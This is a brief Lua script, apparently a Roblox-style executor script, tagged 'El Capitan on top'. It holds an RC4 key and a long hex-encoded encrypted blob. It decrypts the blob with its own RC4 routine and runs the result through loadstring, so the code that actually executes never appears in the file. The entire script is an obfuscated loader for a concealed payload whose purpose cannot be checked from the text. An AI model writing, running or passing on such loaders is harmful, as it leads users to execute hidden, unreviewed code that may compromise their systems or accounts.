--[[ ⚓ El Capitan on top ]]
local k="1e6cd3cc6b0654386958ee58182a45660b67446db01e63cf8e845848ebd3cef9"
local d="02064dfd0963163b896cb2c336c8ce87bd70139c32c8989ab2e12885dad529feaeeac596f174669e12fd1cc7f683a4985f945de8a5eaf3b4d1d8252fd19524a7a2ddcbb930c2758bf658967b2293e509333cdaaa487352e2e20bf33c86ba87894830fde9550ac8bbd1508bcf3e8752d616ffc9c5b38abfd42839068430cbcc3c94cb936dcbf340c533c1ca6a2fe3056b60cf705dd1eec3fe7fbe08b5ede754e977b72eda559b096ec2654322b47be7d6e7bc4f87837018bfbda13ca35e7b35eeda79b7464b56010d4237543485194516e75af60e93a8750e414f49772f5bab16a808731eb3c85fb4755148f1c926ed38a8ca50d9cba1419cdb17b86f5ac13af6c51aad3c31678374f05c3ad725dfa3093017d0f6aa99ff449ebf99160e3ab0f0e46a"
local function hx(s)
  local r={}
  for i=1,#s,2 do r[#r+1]=tonumber(s:sub(i,i+1),16) end
  return r
end
local function rc4(key,data)
  local S={}
  for i=0,255 do S[i]=i end
  local j=0
  for i=0,255 do
    j=(j+S[i]+key[i%#key+1])%256
    S[i],S[j]=S[j],S[i]
  end
  local out={}
  local i,j=0,0
  for n=1,#data do
    i=(i+1)%256
    j=(j+S[i])%256
    S[i],S[j]=S[j],S[i]
    local t=(S[i]+S[j])%256
    out[n]=string.char(bit32.bxor(data[n],S[t]))
  end
  return table.concat(out)
end
local kb=hx(k)
local db=hx(d)
local src=rc4(kb,db)
local fn,err=loadstring(src)
if not fn then error(err) end
fn()
